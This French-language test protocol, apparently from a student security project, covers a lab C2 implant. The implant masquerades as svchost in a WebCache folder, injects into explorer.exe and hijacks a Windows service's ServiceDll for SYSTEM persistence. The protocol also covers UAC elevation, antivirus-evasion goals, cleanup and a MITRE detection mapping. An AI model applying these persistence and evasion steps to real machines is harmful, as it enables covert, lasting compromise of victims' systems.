# Protocole de test — Persistance par hijack de service existant

> **Cadre** : lab isolé (VM Windows 10 x64, VMware). Aucun test hors lab.
> Objectif : démontrer que l'implant survit au reboot de la victime, au
> redémarrage du C2, et à l'arrêt brutal de son processus hôte.

---

## 0. Prérequis

- [ ] VM Windows 10 snapshotée avant tout test (point de retour propre).
- [ ] Session administrateur dans la VM (nécessaire pour modifier un service).
- [ ] Serveur C2 lancé sur la machine hôte : `./server/fsociety-server`.
- [ ] Adresse du C2 vue depuis la VM : sur l'hôte, `ip addr show vmnet8`
      (VMware NAT). La renseigner dans `.env` à la racine du dépôt puis
      relancer `./scripts/build_payload.sh` : l'adresse est **embarquée dans
      le binaire**. Rien à configurer sur la victime. Surcharge runtime
      possible via un `.env`/`config.dat` à côté de la DLL.
- [ ] Noter l'état de Windows Defender (activé/désactivé) pour chaque test :
      le sujet exige la furtivité AV, il faut donc mesurer honnêtement.

## 1. Déploiement dans la VM

1. Copier dans la VM : `fsociety.exe` et `fsociety.enc` (même dossier,
   ex. `C:\Users\Public\`). Moyen simple : `python3 -m http.server` côté
   hôte puis `Invoke-WebRequest` dans la VM.
2. Exécuter **en tant qu'administrateur** : `.\fsociety.exe`.
   Le loader se copie dans `%LOCALAPPDATA%\Microsoft\Windows\WebCache\`
   (`svchost.exe` + `svchost.dll`), s'injecte dans `explorer.exe` et
   s'auto-supprime.
3. Côté opérateur : `./fsociety-controller`, puis `LIST` → un agent
   `agent-<PID>` doit apparaître sous ~5 s.

## 2. T1 — Installation : hijack d'un service existant (`SVC_PERSIST`)

Commande opérateur :

```
TASK agent-XXXX SVC_PERSIST
RESULT agent-XXXX
```

Résultat attendu : `rc=0 (svc=<nom> hijacked: ServiceDll->implant, auto-start, restart-on-failure enabled)`.

> **Note UAC** : si l'agent qui exécute la commande tourne dans `explorer.exe`
> (token filtré), une **invite UAC** apparaît dans la VM : la valider une fois.
> L'implant relance alors la copie cachée du loader en `runas --svc-persist`
> qui effectue l'opération et rend son résultat via `svc_status.txt`. Si
> l'agent tourne déjà en SYSTEM (svchost), l'installation est silencieuse.

**Vérifications dans la VM (avant/après, à capturer pour le jury) :**

```powershell
# Avant l'installation (état d'origine du service choisi)
sc.exe qc <nom>                          # START_TYPE : DEMAND_START
reg query "HKLM\SYSTEM\CurrentControlSet\Services\<nom>\Parameters" /v ServiceDll

# Après l'installation
sc.exe qc <nom>                          # START_TYPE : AUTO_START
reg query "HKLM\SYSTEM\CurrentControlSet\Services\<nom>\Parameters" /v ServiceDll
                                         # -> ...\WebCache\svchost.dll
sc.exe qfailure <nom>                    # actions de reprise : RESTART / 5000
sc.exe query <nom>                       # STATE : RUNNING
tasklist /svc /fi "SERVICES eq <nom>"    # -> l'implant vit dans svchost.exe
```

Le choix du service est automatique : l'implant énumère les services
`svchost.exe` **arrêtés**, non désactivés, hors liste noire (services
critiques/sécurité), et dotés d'un paramètre `ServiceDll`. Le nom retenu est
renvoyé dans le résultat.

## 3. T2 — Redémarrage du C2 (résilience serveur)

1. Host : `pkill -9 fsociety-server`, attendre ~10 s.
2. Relancer `./server/fsociety-server`.
3. `LIST` : l'agent doit se réenregistrer **tout seul en ≤ 35 s** (boucle de
   reconnexion toutes les 30 s de l'implant).
4. `TASK <id> whoami` puis `RESULT <id>` : le flux reprend.

> Variante automatisée sans VM (déjà validée) : `python3 scripts/c2_restart_test.py`
> — 9/9 tests OK avec un agent simulant exactement la boucle de l'implant.

## 4. T3 — Arrêt brutal du processus hôte (résilience victime)

1. Dans la VM, trouver le PID du svchost hébergeant le service :
   `tasklist /svc /fi "SERVICES eq <nom>"`.
2. `taskkill /f /pid <PID>` (le SCM détecte la mort du service).
3. En ≤ 5 s, le SCM relance le service (action `RESTART/5000`), un nouveau
   svchost charge la DLL, et l'agent se réenregistre (vérifier avec `LIST`).
4. Capturer : `Get-WinEvent -LogName System | Where-Object Id -in 7031,7036`
   (arrêt inattendu puis redémarrage du service).

## 5. T4 — Reboot de la victime (persistance au démarrage)

1. `shutdown /r /t 0` dans la VM.
2. Pendant le reboot : `LIST` côté opérateur. L'implant tourne en **SYSTEM**
   via svchost : le beacon doit revenir **avant même l'ouverture de session**
   (argument clé de la démo).
3. Après login : `sc query <nom>` → RUNNING, et
   `tasklist /v /fi "IMAGENAME eq svchost.exe"` → instance en `SYSTEM`.

## 6. T5 — Nettoyage (`SVC_UNPERSIST`)

```
TASK agent-XXXX SVC_UNPERSIST
RESULT agent-XXXX
```

Attendu : `rc=0 (svc=<nom> restored (ServiceDll + original start type))`.

> **Arrêt depuis le service lui-même** : si `SVC_UNPERSIST` est envoyé à
> l'agent qui tourne dans le service détourné, l'arrêt du service peut
> couper l'envoi du `RESULT`. La restauration registre est effectuée **avant**
> l'arrêt pour que le nettoyage reste fiable ; vérifier ensuite avec
> `LIST` et `reg query`.

Vérifier dans la VM : `ServiceDll` et `START_TYPE` restaurés, service
arrêté, plus aucun beacon dans `LIST`, clé de sauvegarde supprimée.

## 7. T6 — Point antivirus (honnêteté du rendu)

```powershell
Start-MpScan -ScanType CustomScan -ScanPath "$env:LOCALAPPDATA\Microsoft\Windows\WebCache"
Get-MpThreatDetection
```

Documenter le résultat tel quel (le sujet valorise la démarche
« connu → détectable → remplacé par mieux »). Piste d'amélioration connue :
direct syscalls + strings obfusquées supplémentaires (chantier `whiterose`).

## 7bis — Constat automatisé dans la VM

Le script `scripts/persistence_vm_check.ps1` ne modifie rien : il lit le
registre, le SCM, `WebCache` et Defender, puis écrit un rapport JSON dans
`%TEMP%`. À copier dans la VM et exécuter en administrateur.

```powershell
# Avant l'installation : services candidats + état initial
.\persistence_vm_check.ps1 -Phase Before

# Après T1 : remplacer <nom> par le service renvoyé par SVC_PERSIST(_MIN)
.\persistence_vm_check.ps1 -Phase After -ServiceName <nom>

# Après T5 : vérifier la restauration
.\persistence_vm_check.ps1 -Phase Cleanup -ServiceName <nom> `
    -OriginalDll '<valeur ServiceDll du Before>' `
    -OriginalStartType <Automatic|Manual|Disabled>
```

Un code de sortie non nul signifie qu'au moins un contrôle a échoué. Le
rapport JSON peut être joint aux preuves du jury.

> **Limite `SVC_PERSIST_MIN`** : l'original est gardé **en mémoire** dans le
> processus qui exécute la commande. Après un redémarrage de la VM, le
> processus a changé : `SVC_UNPERSIST_MIN` ne peut plus restaurer seul.
> Restaurer depuis le snapshot ou avec les valeurs du rapport `Before`.
> Pour un nettoyage après reboot sans snapshot, utiliser `SVC_PERSIST`
> (sauvegarde registre) **dès l'installation**.

---

## Checklist preuves pour le jury

| # | Preuve | Outil |
|---|---|---|
| 1 | ServiceDll avant/après hijack | `reg query` |
| 2 | Service auto-start + failure actions | `sc qc`, `sc qfailure` |
| 3 | Implant vivant dans svchost.exe (SYSTEM) | `tasklist /svc /v` |
| 4 | Relance après `taskkill` | `Get-WinEvent` 7031/7036 |
| 5 | Beacon présent avant login après reboot | `LIST` |
| 6 | Réenregistrement après redémarrage C2 | `LIST` |
| 7 | Restauration complète après `SVC_UNPERSIST` | `reg query`, `sc qc` |
| 8 | Scan Defender | `Start-MpScan` |

## Fiche de résultats — persistance service (à remplir en VM)

| Observation | Valeur relevée |
| --- | --- |
| Snapshot / date / compte utilisé | À compléter |
| Defender avant test (activé, signatures) | À compléter |
| Service choisi par l'implant | À compléter |
| `ServiceDll` d'origine (type inclus) | À compléter |
| `START_TYPE` d'origine | À compléter |
| Sortie de `SVC_PERSIST` (ou `_MIN`) | À compléter |
| Service RUNNING et hébergé par svchost | À compléter |
| T2 : délai de réenregistrement après restart C2 | À compléter |
| T3 : IDs 7031 / 7036 et délai de relance | À compléter |
| T4 : beacon visible avant login | À compléter |
| T5 : `ServiceDll` / `START_TYPE` restaurés | À compléter |
| T6 : détection Defender (nom de menace) | À compléter ou « non détecté » |
| Nettoyage vérifié (snapshot, registre, fichiers) | À compléter |

Un résultat « non testé » est acceptable s'il est explicite ; il ne doit pas
être présenté comme une validation.

## Mapping MITRE ATT&CK

| Technique | ID | Note blue team |
|---|---|---|
| Créer/modifier un service Windows (persistance) | T1543.003 | Surveiller les changements de `ServiceDll` et de type de démarrage (Sysmon Event 13, Events 7045/7036). |
| Hijack d'exécution : faiblesse des permissions du registre services | T1574.011 | Un svchost qui charge une DLL depuis un profil utilisateur (`AppData`) est une anomalie détectable (Autoruns, module path). |
| Élévation via invite UAC (`runas`) | T1548.002 | Une invite UAC sur un binaire inconnu (`svchost.exe` hors System32) est un signal fort ; piste d'amélioration : élévation sans prompt (chantier `privsec`). |
| Reprise sur échec de service (résilience) | — | Event 7031 suivi d'un 7036 rapide = indice de reprise automatique. |

---

## Variante `SVC_PERSIST_MIN` (faible bruit) + T1-T6

`SVC_PERSIST` intact. `SVC_PERSIST_MIN` admin/SYSTEM déjà présent, pas `runas`, pas `svchost.exe`, pas `schtasks`, pas `PERSIST`, pas backup, pas `RESTART`, pas `StartService`, service svchost stopped déjà `AUTO_START`, **1 écriture `ServiceDll`**, `ServiceMain`, original mémoire session. `SVC_UNPERSIST_MIN` restaure `ServiceDll`+type si mémoire sinon snapshot/manuel ; il ne stoppe pas le service (l'instance courante garde la DLL jusqu'à l'arrêt/reboot). Un second `SVC_PERSIST_MIN` est idempotent et les services pointant déjà vers `WebCache\svchost.dll` sont ignorés (pas de double hijack). `fsociety.exe` loader crée encore `WebCache\svchost.*` + injection. `whiterose` minimal. **Rejouer T1->T6 Defender ON. No detection non garanti.** `TASK agent-XXXX SVC_PERSIST_MIN` / `SVC_UNPERSIST_MIN`.
